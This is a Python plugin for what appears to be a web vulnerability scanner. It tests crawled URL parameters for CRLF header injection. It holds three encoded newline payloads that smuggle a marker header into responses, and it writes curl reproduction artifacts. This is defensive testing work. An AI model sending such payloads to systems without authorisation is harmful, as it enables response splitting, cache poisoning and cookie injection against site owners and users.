"""CRLF injection into response headers.

A parameter that lands in a header unsanitised lets the value close the header
and start a new one. The marker header is checked in the response headers first;
if the value is only echoed into the body the finding drops to observed, because
that may be the page and not a header.

Parameters come from whatever the crawl found, not from a name allowlist.
"""

from __future__ import annotations

from core.poc_api import PocContext, PocPlugin, Status
from core.plugin_api import Severity

PAYLOADS = (
    "%0d%0aX-XHG:%20injected",
    "%250d%250aX-XHG:%20injected",
    "%0aX-XHG:%20injected",
)
HEADER = "x-xhg"
MAX_TARGETS = 6


class Crlf(PocPlugin):
    id = "poc.crlf"
    name = "CRLF header injection"
    description = "Injects encoded newlines and looks for a new response header."
    version = "1.1.0"
    order = 88
    needs = ("params",)

    def run(self, ctx: PocContext) -> None:
        for endpoint in ctx.endpoints()[:MAX_TARGETS]:
            if not endpoint.params:
                continue
            url = endpoint.url
            param = endpoint.params[0]
            for payload in PAYLOADS:
                target = ctx.url_with(url, param, payload)
                res = ctx.get(target)
                if res is None or res.blocked or res.error:
                    continue
                if HEADER in res.headers:
                    self._report(ctx, target, param, res, header=True)
                    return
                if HEADER in res.text.lower():
                    self._report(ctx, target, param, res, header=False)
                    return

    def _report(self, ctx, target, param, res, header):
        ctx.emit(
            title=("CRLF injection in '" + param + "'"
                   + ("" if header else " (body only)")),
            severity=Severity.MEDIUM,
            status=Status.CONFIRMED if header else Status.OBSERVED,
            confidence="high" if header else "low",
            category="poc.crlf", url=target, param=param, method="GET",
            evidence=ctx.evidence_block(res, res),
            description=("The injected newline produced a new response header "
                         f"({HEADER})." if header else
                         "The injected newline survives into the output but no "
                         "separate header appeared."),
            impact="Header injection enables response splitting: cache poisoning, "
                   "cookie injection and, with the right payload, script "
                   "execution in the client.",
            remediation="Strip CR and LF from any value copied into a header, or "
                        "encode the value properly.",
            cwe="CWE-113", owasp="A03:2021", tags=["crlf", "headers"],
            artifacts=[ctx.artifact("crlf.sh", ctx.curl("GET", target) + "\n", True)])
